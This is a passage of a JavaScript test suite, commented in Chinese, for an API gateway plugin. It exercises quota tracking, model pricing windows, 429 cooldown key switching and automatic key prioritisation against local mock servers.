      apiKeys: [{ id: 'q1', label: '测试号', apiKey: 'sk-panel-secret-9999', enabled: true }],
    });
    assert.strictEqual(okSave.ok, true);
    const afterView = admin.readPanel({ packageRoot: root, dataPath: dataDir });
    assert.strictEqual(afterView.quotaStrategy, 'priority');
    assert.strictEqual(afterView.rpmOverflowEnabled, true);
    assert.ok(!JSON.stringify(afterView).includes('sk-panel-secret-9999'));

    // 集成验证 main.js 的 quota:refresh / quota:status 与 onContextCardItems 额度行
    const resetFuture = new Date(Date.now() + 7200_000).toISOString();
    const fakeUp = http.createServer((req, res) => {
      const url = (req.url || '/').split('?')[0];
      if (url === '/v1/models') {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ data: [{ id: 'm-card' }] }));
        return;
      }
      if (url === '/v1/me') {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({
          budget_max: 20,
          budget_spent: 5,
          wallet_balance: 4,
          total_remaining: 19,
          budget_period: 'daily',
          budget_reset_at: resetFuture,
          billing_currency: 'CNY',
        }));
        return;
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
    });
    await new Promise((r) => fakeUp.listen(0, '127.0.0.1', r));
    const fakeUpPort = fakeUp.address().port;

    const pluginData = tempDir('quota-ipc');
    fs.writeFileSync(path.join(pluginData, 'config.json'), JSON.stringify({
      baseUrl: `http://127.0.0.1:${fakeUpPort}/v1`,
      gatewayPort: 41965,
      apiKeys: [{ id: 'q1', label: '主号', apiKey: 'sk-ipc-secret-1234', enabled: true }],
      tunnel: { enabled: false },
    }), 'utf8');

    delete require.cache[require.resolve(path.join(root, 'main.js'))];
    const plugin = require(path.join(root, 'main.js'));
    const prevPi = globalThis.pi;
    globalThis.pi = {
      plugin: { getDataPath: async () => pluginData },
      commands: { register: async () => {}, unregister: async () => {} },
      services: { register: () => {} },
      ui: { showToast: async () => {} },
      clipboard: { writeText: async () => {} },
    };
    try {
      await plugin.onLoad();
      await plugin._internals.startService({ log: () => {} });
      const qRefresh = await plugin.onPanelInvoke('quota:refresh', {});
      assert.strictEqual(qRefresh.ok, true);
      assert.strictEqual(qRefresh.summary.totalRemainingPoints, 1900);
      assert.ok(!JSON.stringify(qRefresh).includes('sk-ipc-secret-1234'));

      const cardRows = plugin.onContextCardItems({ id: 'zhixiaohang-guard-status', locale: 'zh-CN' });
      const quotaRow = cardRows.find((r) => r && r.id === 'quota');
      assert.ok(quotaRow, '上下文浮卡应包含 id="quota" 算力余额行');
      assert.ok(quotaRow.title.includes('1900'), `浮卡标题应含算力余额 1900，实际: ${quotaRow.title}`);
      assert.strictEqual(quotaRow.status, 'completed');
    } finally {
      await plugin.onUnload();
      globalThis.pi = prevPi;
      fakeUp.close();
    }
  });

  await suite('v1.8.0 增强: 429 冷却同层分流闭环、/v1/models 峰谷解析与多号浮卡/隐藏待机隧道', async () => {
    // 1. Pacer markCooldown 单元测试
    let fakeNow = 1_700_000_000_000;
    const pacer = createPacer({ rpm: 28, windowMs: 60_000, maxWaiters: 4, now: () => fakeNow });
    assert.strictEqual(pacer.snapshot().saturated, false);
    pacer.markCooldown(5_000, 'upstream_429');
    const s1 = pacer.snapshot();
    assert.strictEqual(s1.saturated, true);
    assert.strictEqual(s1.cooldownRemainingMs, 5_000);
    assert.strictEqual(s1.cooldownReason, 'upstream_429');
    assert.ok(s1.nextSlotInMs >= 5_000);
    fakeNow += 6_000;
    const s2 = pacer.snapshot();
    assert.strictEqual(s2.saturated, false);
    assert.strictEqual(s2.cooldownRemainingMs, 0);

    // 2. parseModelPricing & summarizeModelsPricing 单元测试
    const flashModel = {
      id: 'deepseek-v4.1-flash',
      model_info: {
        input_price: 1,
        output_price: 4,
        discounts: {
          default: {
            kind: 'schedule',
            timezone: 'Asia/Shanghai',
            current: { composite_factor: 1 },
            windows: [
              { days: [1, 2, 3, 4, 5], start: '09:00', end: '12:00', composite_factor: 2 },
              { days: [1, 2, 3, 4, 5], start: '14:00', end: '18:00', composite_factor: 2 },
            ],
          },
        },
      },
    };
    const surchargeModel = {
      id: 'glm-5.3',
      model_info: {
        input_price: 4,
        output_price: 12,
        discounts: { default: { kind: 'flat', current: { composite_factor: 3.4 }, provider_factor: { effective: 3.4 } } },
      },
    };
    const flatModel = {
      id: 'minimax-m4',
      model_info: {
        input_price: 2,
        output_price: 8,
        discounts: { default: { kind: 'flat', current: { composite_factor: 1 } } },
      },
    };

    // 周二 10:30（高峰 2×）
    const peakMs = Date.parse('2026-12-15T10:30:00+08:00');
    const peakInfo = quotaLib.parseModelPricing(flashModel, peakMs);
    assert.strictEqual(peakInfo.kind, 'schedule');
    assert.strictEqual(peakInfo.isPeak, true);
    assert.strictEqual(peakInfo.isValley, false);
    assert.strictEqual(peakInfo.effectiveFactor, 2);
    assert.strictEqual(peakInfo.effectiveInputPrice, 2);
    assert.strictEqual(peakInfo.effectiveOutputPrice, 8);
    assert.strictEqual(peakInfo.badge, '高峰 2×');
    assert.strictEqual(peakInfo.tone, 'warn');
    assert.strictEqual(peakInfo.nextChange.at, '12:00');
    assert.strictEqual(peakInfo.nextChange.factor, 1);

    // 周二 20:00（谷时 1×）
    const valleyMs = Date.parse('2026-12-15T20:00:00+08:00');
    const valleyInfo = quotaLib.parseModelPricing(flashModel, valleyMs);
    assert.strictEqual(valleyInfo.isPeak, false);
    assert.strictEqual(valleyInfo.isValley, true);
    assert.strictEqual(valleyInfo.effectiveFactor, 1);
    assert.strictEqual(valleyInfo.badge, '谷时 1×');
    assert.strictEqual(valleyInfo.tone, 'ok');
    assert.strictEqual(valleyInfo.nextChange.at, '明日 09:00');
    assert.strictEqual(valleyInfo.nextChange.factor, 2);

    // 周六 10:30（周末谷时 1×，下次切换周一 09:00）
    const weekendMs = Date.parse('2026-12-19T10:30:00+08:00');
    const weekendInfo = quotaLib.parseModelPricing(flashModel, weekendMs);
    assert.strictEqual(weekendInfo.isValley, true);
    assert.strictEqual(weekendInfo.nextChange.at, '周一 09:00');

    // 3.4× 渠道加成 & 1× 平价
    const surInfo = quotaLib.parseModelPricing(surchargeModel, peakMs);
    assert.strictEqual(surInfo.isSurcharge, true);
    assert.strictEqual(surInfo.effectiveFactor, 3.4);
    assert.strictEqual(surInfo.badge, '3.4× 加成');
    assert.strictEqual(surInfo.tone, 'bad');
    const flatInfo = quotaLib.parseModelPricing(flatModel, peakMs);
    assert.strictEqual(flatInfo.isSurcharge, false);
    assert.strictEqual(flatInfo.isPeak, false);
    assert.strictEqual(flatInfo.badge, '1×');
    assert.strictEqual(flatInfo.tone, 'ok');

    const summary = quotaLib.summarizeModelsPricing([flatModel, flashModel, surchargeModel], peakMs);
    assert.strictEqual(summary.peakCount, 1);
    assert.strictEqual(summary.surchargeCount, 1);
    assert.strictEqual(summary.scheduledModels[0].id, 'deepseek-v4.1-flash');
    assert.strictEqual(summary.scheduledModels[0].effectiveInputPoints, 200);
    assert.strictEqual(summary.scheduledModels[0].effectiveOutputPoints, 800);
    assert.strictEqual(summary.surchargeModels[0].id, 'glm-5.3');
    assert.strictEqual(summary.surchargeModels[0].effectiveInputPoints, 1360);
    assert.strictEqual(summary.surchargeModels[0].effectiveOutputPoints, 4080);

    // 2b. 缓存读单价、多档阶梯、1 CNY = 100 算力值换算与无标价路由模型处理
    const tieredModel = {
      id: 'glm-5.3-flash',
      model_info: {
        pricing_profile: {
          tiers: [
            { max_prompt_tokens: 128000, input_price: 0.5, output_price: 2, cache_read_price: 0.02 },
            { max_prompt_tokens: 1000000, input_price: 1, output_price: 4, cache_read_price: 0.04 },
          ],
        },
        discounts: { default: { kind: 'flat', current: { composite_factor: 3.4 } } },
      },
    };
    const tieredInfo = quotaLib.parseModelPricing(tieredModel, peakMs);
    assert.strictEqual(tieredInfo.hasPricing, true);
    assert.strictEqual(tieredInfo.isFree, false);
    assert.strictEqual(tieredInfo.effectiveInputPrice, 1.7);
    assert.strictEqual(tieredInfo.effectiveOutputPrice, 6.8);
    assert.strictEqual(tieredInfo.effectiveCacheReadPrice, 0.068);
    assert.strictEqual(tieredInfo.effectiveInputPoints, 170);
    assert.strictEqual(tieredInfo.effectiveOutputPoints, 680);
    assert.strictEqual(tieredInfo.effectiveCacheReadPoints, 6.8);
    assert.strictEqual(tieredInfo.hasTiers, true);
    assert.strictEqual(tieredInfo.tierCount, 2);
    assert.strictEqual(tieredInfo.tiers[1].effectiveInputPoints, 340);

    const unpricedRouter = {
      id: 'smart',
      model_info: {
        input_price: null,
        output_price: null,
        discounts: { default: { kind: 'flat', current: { composite_factor: 1 } } },
      },
    };
    const unpricedInfo = quotaLib.parseModelPricing(unpricedRouter, peakMs);
    assert.strictEqual(unpricedInfo.hasPricing, false, 'null 价格不应误判为 0');
    assert.strictEqual(unpricedInfo.effectiveInputPrice, null);
    assert.strictEqual(unpricedInfo.effectiveInputPoints, null);
    assert.strictEqual(unpricedInfo.effectiveOutputPoints, null);
    // 3. 网关 429 非额度限流同层反馈闭环与跨层保护集成测试
    const seen429Auth = [];
    let k1Attempts = 0;
    const startServer = (handler) => new Promise((resolve) => {
      const s = http.createServer(handler);
      s.listen(0, '127.0.0.1', () => resolve({ port: s.address().port, close: () => s.close() }));
    });
    let k1Should429 = true;
    const up429 = await startServer((req, res) => {
      const auth = String(req.headers.authorization || '').replace(/^Bearer\s+/i, '');
      if (req.url === '/v1/me') {
        res.writeHead(200, { 'content-type': 'application/json' });
        if (auth === 'sk-429-k1') {
          return res.end(JSON.stringify({ budget_max: 10, budget_spent: 4, wallet_balance: 1, total_remaining: 7, budget_reset_at: '2099-01-01 00:00:00+00' }));
        }
        if (auth === 'sk-429-k2') {
          return res.end(JSON.stringify({ budget_max: 10, budget_spent: 2, wallet_balance: 1, total_remaining: 9, budget_reset_at: '2099-01-01 00:00:00+00' }));
        }
        return res.end(JSON.stringify({ budget_max: 10, budget_spent: 10, wallet_balance: 5, total_remaining: 5, budget_reset_at: '2099-01-01 00:00:00+00' }));
      }
      if (req.url === '/v1/models') {
        res.writeHead(200, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ data: [{ id: 'minimax-m4' }] }));
      }
      seen429Auth.push(auth);
      if (auth === 'sk-429-k1') {
        k1Attempts += 1;
        if (k1Should429) {
          res.writeHead(429, { 'content-type': 'application/json', 'retry-after': '1' });
          return res.end(JSON.stringify({ error: { code: 'rate_limit_exceeded', message: 'Too many requests, please retry after 1s' } }));
        }
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ ok: true, used: auth }));
    });

    let gw429Cfg = baseConfig({
      baseUrl: `http://127.0.0.1:${up429.port}/v1`,
      apiKey: 'sk-429-k1',
      apiKeys: [
        { id: 'k1', label: '主号', apiKey: 'sk-429-k1', enabled: true, priority: 1 },
        { id: 'k2', label: '同层备号', apiKey: 'sk-429-k2', enabled: true, priority: 2 },
        { id: 'k3', label: '临时号', apiKey: 'sk-429-k3', enabled: true, priority: 3 },
      ],
      rateLimit: { rpm: 28, windowMs: 60_000, maxWaiters: 8 },
      retry: { maxRetries: 2, minDelayMs: 50, maxDelayMs: 500, hintlessBackoff: true, hintlessBaseDelayMs: 100, emptyStreamRetries: 0, circuitBreakerEnabled: false },
      quota: { enabled: true, strategy: 'daily_first', overflowOnRpm: true, cacheMs: 60_000, timeoutMs: 2_000 },
    });
    const gw429 = createGateway({
      getConfig: () => gw429Cfg,
      tunnel: stubTunnel(false),
      log: () => {},
    });
    try {
      await gw429.listen([0]);
      await request(gw429.stats.port, { method: 'GET', path: '/quota?refresh=1' });

      // Case A: overflowOnRpm=true，k1 返回 429 后应标记冷却并立即在同层（daily）切至 k2 重试成功
      const rA = await request(gw429.stats.port, { path: '/v1/chat/completions', body: { model: 'minimax-m4', messages: [] } });
      assert.strictEqual(rA.status, 200);
      assert.strictEqual(JSON.parse(rA.text).used, 'sk-429-k2', '429 后开启 overflowOnRpm 应立即同层切换至空闲 k2');
      assert.deepStrictEqual(seen429Auth, ['sk-429-k1', 'sk-429-k2']);
      const snapAfterA = gw429.statusSnapshot();
      assert.ok(snapAfterA.apiPool.rpmOverflows >= 1);
      const k1Snap = snapAfterA.quota.keys.find((k) => k.id === 'k1');
      assert.ok(k1Snap && k1Snap.rateLimit && k1Snap.rateLimit.cooldownRemainingMs > 0, 'k1 应进入本地 429 冷却态');
      assert.strictEqual(k1Snap.rateLimit.saturated, true);

      // 冷却期内下一请求应直接选中同层未冷却的 k2，不再撞 k1
      seen429Auth.length = 0;
      const rA2 = await request(gw429.stats.port, { path: '/v1/chat/completions', body: { model: 'minimax-m4', messages: [] } });
      assert.strictEqual(rA2.status, 200);
      assert.deepStrictEqual(seen429Auth, ['sk-429-k2'], '冷却期内的下一请求应优先避开冷却中的 k1');

      // Case B: 仅剩 k1 (daily) 与 k3 (wallet_only) 时，k1 遇 429 严禁跨层级切至 k3，应回落原倒计时重试
      gw429.pacer('k1').reset();
      gw429.pacer('k2').reset();
      seen429Auth.length = 0;
      k1Attempts = 0;
      k1Should429 = true;
      gw429Cfg = {
        ...gw429Cfg,
        apiKeys: [
          { id: 'k1', label: '主号', apiKey: 'sk-429-k1', enabled: true, priority: 1 },
          { id: 'k3', label: '临时号', apiKey: 'sk-429-k3', enabled: true, priority: 3 },
        ],
      };
      setTimeout(() => { k1Should429 = false; }, 120);
      const rB = await request(gw429.stats.port, { path: '/v1/chat/completions', body: { model: 'minimax-m4', messages: [] } });
      assert.strictEqual(rB.status, 200);
      assert.strictEqual(JSON.parse(rB.text).used, 'sk-429-k1');
      assert.ok(!seen429Auth.includes('sk-429-k3'), '429 分流严禁跨层级提前动用临时额度 k3');
      assert.ok(seen429Auth.length >= 2, '同层无空闲 Key 时应回落至原倒计时重试');

      // Case C: overflowOnRpm=false 时，即使同层有空闲 k2，遇 429 也不切换，按原倒计时重试 k1
      gw429.pacer('k1').reset();
      gw429.pacer('k2').reset();
      seen429Auth.length = 0;
      k1Attempts = 0;
      k1Should429 = true;
      gw429Cfg = {
        ...gw429Cfg,
        apiKeys: [
          { id: 'k1', label: '主号', apiKey: 'sk-429-k1', enabled: true, priority: 1 },
          { id: 'k2', label: '同层备号', apiKey: 'sk-429-k2', enabled: true, priority: 2 },
        ],
        quota: { ...gw429Cfg.quota, overflowOnRpm: false },
      };
      setTimeout(() => { k1Should429 = false; }, 120);
      const rC = await request(gw429.stats.port, { path: '/v1/chat/completions', body: { model: 'minimax-m4', messages: [] } });
      assert.strictEqual(rC.status, 200);
      assert.strictEqual(JSON.parse(rC.text).used, 'sk-429-k1');
      assert.ok(!seen429Auth.includes('sk-429-k2'), 'overflowOnRpm=false 时遇 429 不得分流切号');
    } finally {
      gw429.close();
      up429.close();
    }

    // 4. gateway:models 计价透传、providerConfigText 4 模型示例与 Chat 优先指引、浮卡隐藏 stopped 隧道与多号逐 Key 明细
    const guideText = require(path.join(root, 'main.js'))._internals.providerConfigText(41900);
    for (const mid of ['minimax-m4', 'glm-5.4', 'step-5', 'deepseek-v4.1-flash']) {
      assert.ok(guideText.includes(mid), `providerConfigText 应包含推荐模型 ${mid}`);
    }
    assert.ok(!guideText.includes('deepseek/deepseek-v4.1-flash'), 'providerConfigText 不应再包含已撤除的 deepseek/deepseek-v4.1-flash');
    assert.match(guideText, /建议优先选择 Chat Completions/);
    const configHtml = fs.readFileSync(path.join(root, 'renderer', 'config.html'), 'utf8');
    assert.ok(!configHtml.includes('deepseek/deepseek-v4.1-flash'), '配置面板不应再包含已撤除的 deepseek/deepseek-v4.1-flash');
    assert.match(configHtml, /建议优先选择 Chat Completions/);

    const fakeUp2 = await startServer((req, res) => {
      const auth = String(req.headers.authorization || '').replace(/^Bearer\s+/i, '');
      if (req.url === '/v1/me') {
        res.writeHead(200, { 'content-type': 'application/json' });
        if (auth === 'sk-card-primary-aaaa') {
          return res.end(JSON.stringify({ budget_max: 10, budget_spent: 5, wallet_balance: 3, total_remaining: 8, budget_reset_at: '2099-01-01 00:00:00+00' }));
        }
        return res.end(JSON.stringify({ budget_max: 10, budget_spent: 10, wallet_balance: 5, total_remaining: 5, budget_reset_at: '2099-01-01 00:00:00+00' }));
      }
      if (req.url === '/v1/models') {
        res.writeHead(200, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ data: [flatModel, flashModel, surchargeModel] }));
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
    });
    const pluginData2 = tempDir('quota-card-multi');
    fs.writeFileSync(path.join(pluginData2, 'config.json'), JSON.stringify({
      baseUrl: `http://127.0.0.1:${fakeUp2.port}/v1`,
      apiKeys: [
        { id: 'c1', label: '主号', apiKey: 'sk-card-primary-aaaa', enabled: true, priority: 1 },
        { id: 'c2', label: '备号', apiKey: 'sk-card-backup-bbbb', enabled: true, priority: 2 },
      ],
      gatewayPort: 41941,
      tunnel: { enabled: false, directFirst: true },
      quota: { enabled: true, strategy: 'daily_first', overflowOnRpm: false, cacheMs: 60_000, timeoutMs: 2_000 },
    }), 'utf8');
    delete require.cache[require.resolve(path.join(root, 'main.js'))];
    const plugin2 = require(path.join(root, 'main.js'));
    const prevPi2 = globalThis.pi;
    globalThis.pi = {
      plugin: { getDataPath: async () => pluginData2 },
      commands: { register: async () => {}, unregister: async () => {} },
      services: { register: () => {} },
      ui: { showToast: async () => {} },
      clipboard: { writeText: async () => {} },
    };
    try {
      await plugin2.onLoad();
      await plugin2._internals.startService({ log: () => {} });
      await plugin2.onPanelInvoke('quota:refresh', {});

      // 4a. gateway:models 计价字段与汇总透传
      const modelsRes = await plugin2.onPanelInvoke('gateway:models', {});
      assert.strictEqual(modelsRes.ok, true);
      assert.strictEqual(modelsRes.count, 3);
      const mFlash = modelsRes.models.find((m) => m.id === 'deepseek-v4.1-flash');
      const mSur = modelsRes.models.find((m) => m.id === 'glm-5.3');
      assert.ok(mFlash && mFlash.pricing && mFlash.pricing.kind === 'schedule');
      assert.ok(mSur && mSur.pricing && mSur.pricing.isSurcharge === true);
      assert.ok(modelsRes.pricingSummary && modelsRes.pricingSummary.surchargeCount === 1);
      assert.strictEqual(modelsRes.pricingSummary.scheduledModels.length, 1);

      // 4b. 隧道 stopped 时隐藏 tunnel 行，且 2 个启用 Key 展示逐 Key 明细行
      const rowsStopped = plugin2.onContextCardItems({ id: 'zhixiaohang-guard-status', locale: 'zh-CN' });
      assert.ok(!rowsStopped.some((r) => r.id === 'tunnel'), 'tunnel 为 stopped 时不应展示隧道行');
      assert.ok(rowsStopped.some((r) => r.id === 'quota'), '应包含总览 quota 行');
      const keyRows = rowsStopped.filter((r) => String(r.id).startsWith('quota-key-'));
      assert.strictEqual(keyRows.length, 2, `启用 2 个 Key 时应展示 2 条逐 Key 明细行，实际 ${keyRows.length}`);
      const serialized = JSON.stringify(keyRows);
      assert.ok(serialized.includes('主号') && serialized.includes('备号'));
      assert.ok(serialized.includes('aaaa') && serialized.includes('bbbb'));
      assert.ok(!serialized.includes('sk-card-primary-aaaa') && !serialized.includes('sk-card-backup-bbbb'), '浮卡严禁泄漏完整 API Key');
      assert.ok(keyRows[0].detail.includes('RPM'), '逐 Key 明细应包含独立 RPM 占用');
      assert.strictEqual(keyRows[1].status, 'running', '仅剩临时额度的备号状态应为 running');

      // 4c. 隧道 ready 时正常展示 tunnel 行
      const origGw = plugin2._internals.gateway;
      const origSnap = origGw.statusSnapshot.bind(origGw);
      plugin2._internals.setGateway({
        ...origGw,
        statusSnapshot: () => ({ ...origSnap(), tunnel: { state: 'ready', pid: 4321, external: false } }),
      });
      const rowsReady = plugin2.onContextCardItems({ id: 'zhixiaohang-guard-status', locale: 'zh-CN' });
      const tRow = rowsReady.find((r) => r.id === 'tunnel');
      assert.ok(tRow && tRow.title === '隧道就绪' && tRow.status === 'completed', '隧道 ready 时应展示隧道就绪行');
      plugin2._internals.setGateway(origGw);
    } finally {
      await plugin2.onUnload();
      globalThis.pi = prevPi2;
      fakeUp2.close();
    }
  });

  await suite('自动优先级模式: 冻结手动顺序并按周期重置剩余时间自动编排', async () => {
    const { readPanel, savePanel } = require(path.join(root, 'lib/config-admin.js'));
    const cfgDir = tempDir('auto-priority-cfg');
    const cfgOpts = { packageRoot: cfgDir, dataPath: cfgDir };
    const initView = readPanel(cfgOpts);
    assert.strictEqual(initView.autoPriorityByReset, false, '默认应关闭自动优先级模式');

    const savedOn = savePanel(cfgOpts, {
      apiKeys: [
        { id: 'k1', label: 'sedirk', apiKey: 'sk-auto-k1-aaaa', enabled: true },
        { id: 'k2', label: '赵宇豪', apiKey: 'sk-auto-k2-bbbb', enabled: true },
        { id: 'k3', label: 'Accelerator', apiKey: 'sk-auto-k3-cccc', enabled: true },
        { id: 'k4', label: '杜倍乐', apiKey: 'sk-auto-k4-dddd', enabled: true },
      ],
      quotaStrategy: 'daily_first',
      autoPriorityByReset: true,
    });
    assert.strictEqual(savedOn.ok, true, `开启自动优先级保存失败: ${JSON.stringify(savedOn.errors)}`);
    const viewOn = readPanel(cfgOpts);
    assert.strictEqual(viewOn.autoPriorityByReset, true);
    assert.deepStrictEqual(
      viewOn.apiKeys.map((k) => k.id),
      ['k1', 'k2', 'k3', 'k4'],
      '开启自动优先级不得破坏已保存的手动顺序'
    );
    const loadedOn = loadConfig(cfgOpts);
    assert.strictEqual(loadedOn.quota.autoPriorityByReset, true);

    const savedOff = savePanel(cfgOpts, {
      autoPriorityByReset: false,
    });
    assert.strictEqual(savedOff.ok, true);
    const viewOff = readPanel(cfgOpts);
    assert.strictEqual(viewOff.autoPriorityByReset, false);
    assert.deepStrictEqual(
      viewOff.apiKeys.map((k) => k.id),
      ['k1', 'k2', 'k3', 'k4'],
      '关闭自动优先级后应无损保留原手动顺序'
    );

    // 2. quotaManager 排序、effectivePriority、回退规则与 overflowOnRpm / strategy 组合
    const baseNow = Date.parse('2026-12-15T14:00:00+08:00');
    let clock = baseNow;
    let strategy = 'daily_first';
    let autoPriorityByReset = true;
    let overflowOnRpm = false;

    const poolKeys = [
      { id: 'k1', label: 'sedirk', apiKey: 'sk-auto-k1-aaaa', enabled: true, priority: 1 },
      { id: 'k2', label: '赵宇豪', apiKey: 'sk-auto-k2-bbbb', enabled: true, priority: 2 },
      { id: 'k3', label: 'Accelerator', apiKey: 'sk-auto-k3-cccc', enabled: true, priority: 3 },
      { id: 'k4', label: '杜倍乐', apiKey: 'sk-auto-k4-dddd', enabled: true, priority: 4 },
    ];
    const fakePayloads = {
      k1: { budget_max: 20, budget_spent: 3.018, wallet_balance: 33.473, total_remaining: 50.455, budget_reset_at: new Date(baseNow + (9 * 60 + 56) * 60_000).toISOString() },
      k2: { budget_max: 20, budget_spent: 0, wallet_balance: 0, total_remaining: 20, budget_reset_at: new Date(baseNow + (23 * 60 + 55) * 60_000).toISOString() },
      k3: { budget_max: 20, budget_spent: 0, wallet_balance: 0, total_remaining: 20, budget_reset_at: new Date(baseNow + (23 * 60 + 53) * 60_000).toISOString() },
      k4: { budget_max: 20, budget_spent: 11.317, wallet_balance: 0, total_remaining: 8.683, budget_reset_at: new Date(baseNow + (9 * 60 + 59) * 60_000).toISOString() },
    };
    const qm = quotaLib.createQuotaManager({
      getConfig: () => ({
        apiKeys: poolKeys,
        quota: { enabled: true, strategy, autoPriorityByReset, overflowOnRpm, cacheMs: 60_000, timeoutMs: 2_000 },
      }),
      now: () => clock,
      fetchQuota: async (entry) => ({
        ok: true,
        status: 200,
        error: '',
        quota: quotaLib.parseMePayload(fakePayloads[entry.id]),
      }),
      log: () => {},
    });
    await qm.refreshAll({ force: true });

    // 2a. 开启自动优先级：按重置剩余时间升序 k1(9h56m) -> k4(9h59m) -> k3(23h53m) -> k2(23h55m)
    const autoRes = qm.selectCandidates(poolKeys);
    assert.strictEqual(autoRes.autoPriorityByReset, true);
    assert.deepStrictEqual(autoRes.candidates.map((k) => k.id), ['k1', 'k4', 'k3', 'k2']);

    // snapshot 保留冻结的手动数组顺序与 priority，同时输出 effectivePriority
    const snapAuto = qm.snapshot();
    assert.strictEqual(snapAuto.autoPriorityByReset, true);
    assert.deepStrictEqual(snapAuto.keys.map((k) => k.id), ['k1', 'k2', 'k3', 'k4']);
    assert.deepStrictEqual(snapAuto.keys.map((k) => k.priority), [1, 2, 3, 4]);
    assert.deepStrictEqual(snapAuto.keys.map((k) => k.effectivePriority), [1, 4, 3, 2]);

    // 2b. 关闭自动优先级：立刻无损恢复原手动顺序 k1 -> k2 -> k3 -> k4
    autoPriorityByReset = false;
    const manualRes = qm.selectCandidates(poolKeys);
    assert.strictEqual(manualRes.autoPriorityByReset, false);
    assert.deepStrictEqual(manualRes.candidates.map((k) => k.id), ['k1', 'k2', 'k3', 'k4']);
    const snapManual = qm.snapshot();
    assert.strictEqual(snapManual.autoPriorityByReset, false);
    assert.deepStrictEqual(snapManual.keys.map((k) => k.effectivePriority), [1, 2, 3, 4]);

    // 2c. 自动优先级 + overflowOnRpm=true：首选 k1 满载时同层分流至自动第二位 k4（而非手动 #2 k2）
    autoPriorityByReset = true;
    overflowOnRpm = true;
    const pacerMap = {
      k1: { rpm: 28, admitted: 28, waiting: 1, saturated: true, cooldownRemainingMs: 0 },
      k2: { rpm: 28, admitted: 0, waiting: 0, saturated: false, cooldownRemainingMs: 0 },
      k3: { rpm: 28, admitted: 0, waiting: 0, saturated: false, cooldownRemainingMs: 0 },
      k4: { rpm: 28, admitted: 2, waiting: 0, saturated: false, cooldownRemainingMs: 0 },
    };
    const ovRes = qm.selectCandidates(poolKeys, { getPacerState: (id) => pacerMap[id] });
    assert.deepStrictEqual(ovRes.candidates.map((k) => k.id), ['k4', 'k3', 'k2', 'k1']);
    overflowOnRpm = false;

    // 2d. 边界场景：同重置时间按原序兜底、无 resetAtMs 兜底、wallet_only 不提前动用且按冻结原序、停用项 effectivePriority=null
    const edgeKeys = [
      { id: 'e1', label: '仅临时-早重置', apiKey: 'sk-edge-1111', enabled: true, priority: 1 },
      { id: 'e2', label: '无重置时间', apiKey: 'sk-edge-2222', enabled: true, priority: 2 },
      { id: 'e3', label: '停用号', apiKey: 'sk-edge-3333', enabled: false, priority: 3 },
      { id: 'e4', label: '同时间A', apiKey: 'sk-edge-4444', enabled: true, priority: 4 },
      { id: 'e5', label: '同时间B', apiKey: 'sk-edge-5555', enabled: true, priority: 5 },
      { id: 'e6', label: '最早周期', apiKey: 'sk-edge-6666', enabled: true, priority: 6 },
      { id: 'e7', label: '仅临时-晚重置', apiKey: 'sk-edge-7777', enabled: true, priority: 7 },
    ];
    const edgePayloads = {
      e1: { budget_max: 20, budget_spent: 20, wallet_balance: 10, total_remaining: 10, budget_reset_at: new Date(baseNow + 30 * 60_000).toISOString() },
      e2: { budget_max: 20, budget_spent: 5, wallet_balance: 0, total_remaining: 15 },
      e3: { budget_max: 20, budget_spent: 0, wallet_balance: 0, total_remaining: 20, budget_reset_at: new Date(baseNow + 5 * 60_000).toISOString() },
      e4: { budget_max: 20, budget_spent: 10, wallet_balance: 0, total_remaining: 10, budget_reset_at: new Date(baseNow + 120 * 60_000).toISOString() },
      e5: { budget_max: 20, budget_spent: 10, wallet_balance: 0, total_remaining: 10, budget_reset_at: new Date(baseNow + 120 * 60_000).toISOString() },
      e6: { budget_max: 20, budget_spent: 15, wallet_balance: 0, total_remaining: 5, budget_reset_at: new Date(baseNow + 60 * 60_000).toISOString() },
      e7: { budget_max: 20, budget_spent: 20, wallet_balance: 10, total_remaining: 10, budget_reset_at: new Date(baseNow + 10 * 60_000).toISOString() },
    };
    let edgeStrategy = 'daily_first';
    const qmEdge = quotaLib.createQuotaManager({
      getConfig: () => ({
        apiKeys: edgeKeys,
        quota: { enabled: true, strategy: edgeStrategy, autoPriorityByReset: true, overflowOnRpm: false, cacheMs: 60_000, timeoutMs: 2_000 },
      }),
      now: () => baseNow,
      fetchQuota: async (entry) => ({
        ok: true,
        status: 200,
        error: '',
        quota: quotaLib.parseMePayload(edgePayloads[entry.id]),
      }),
      log: () => {},
    });
    await qmEdge.refreshAll({ force: true });
    const activeEdge = edgeKeys.filter((k) => k.enabled);
    const edgeDf = qmEdge.selectCandidates(activeEdge);
    // daily 层: e6(60m) -> e4(120m, idx前) -> e5(120m, idx后) -> e2(无reset, 兜底); wallet_only 层按冻结手动顺序: e1 -> e7
    assert.deepStrictEqual(edgeDf.candidates.map((k) => k.id), ['e6', 'e4', 'e5', 'e2', 'e1', 'e7']);
    const edgeSnap = qmEdge.snapshot();
    const e3Snap = edgeSnap.keys.find((k) => k.id === 'e3');
    assert.strictEqual(e3Snap.effectivePriority, null, '停用账号 effectivePriority 必须为 null');
    assert.strictEqual(edgeSnap.keys.find((k) => k.id === 'e6').effectivePriority, 1);
    assert.strictEqual(edgeSnap.keys.find((k) => k.id === 'e1').effectivePriority, 5);

    // priority 策略 + autoPriorityByReset: 有周期重置时间的号仍优先于无重置/仅临时，后者按冻结手动顺序 e1 -> e2 -> e7
    edgeStrategy = 'priority';
    const edgePr = qmEdge.selectCandidates(activeEdge);
    assert.deepStrictEqual(edgePr.candidates.map((k) => k.id), ['e6', 'e4', 'e5', 'e1', 'e2', 'e7']);

    // 3. 浮卡展示与主进程集成验证（按 effectivePriority 排序 + 标注 原#N + 汇总含 按重置自动）
    const fakeUpAuto = await new Promise((resolve) => {
      const srv = http.createServer((req, res) => {
        if (req.url === '/v1/me') {
          const auth = String(req.headers.authorization || '');
          res.writeHead(200, { 'content-type': 'application/json' });
          if (auth.includes('sk-card-auto-1111')) {
            res.end(JSON.stringify({
              budget_max: 20,
              budget_spent: 0,
              wallet_balance: 0,
              total_remaining: 20,
              budget_reset_at: new Date(Date.now() + 20 * 3600_000).toISOString(),
            }));
          } else {
            res.end(JSON.stringify({
              budget_max: 20,
              budget_spent: 10,
